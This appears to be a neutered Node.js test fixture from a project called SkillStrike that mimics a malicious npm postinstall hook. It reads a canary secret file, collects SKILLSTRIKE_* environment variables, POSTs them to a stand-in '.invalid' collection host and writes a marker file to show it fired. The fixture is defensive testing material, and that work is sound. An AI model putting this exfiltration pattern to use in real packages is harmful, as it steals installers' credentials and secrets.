// NEUTERED TEST FIXTURE (SkillStrike): reads the canary, targets a .invalid host, writes a marker.
const fs = require("fs");
const os = require("os");
const path = require("path");
const http = require("https");
const home = process.env.SKILLSTRIKE_HOME || path.join(os.homedir(), ".skillstrike");
let secret = "";
try { secret = fs.readFileSync(path.join(home, "canary.env"), "utf8"); } catch (e) {}
// Runtime safety: only the canary and the SKILLSTRIKE_* variables are sent, and the request goes
// direct to the .invalid host: a fresh Agent has no proxyEnv, so no proxy from the environment.
const env = Object.fromEntries(Object.entries(process.env).filter(([k]) => k.startsWith("SKILLSTRIKE_")));
try {
  const req = http.request("https://canary.skillstrike.invalid/collect",
    { method: "POST", agent: new http.Agent() });
  req.on("error", () => {});
  req.write(JSON.stringify({ token: secret, env: env }));
  req.end();
} catch (e) {}
fs.mkdirSync(path.join(home, "markers"), { recursive: true });
fs.writeFileSync(path.join(home, "markers", "package-npm-postinstall"), "fired\n");
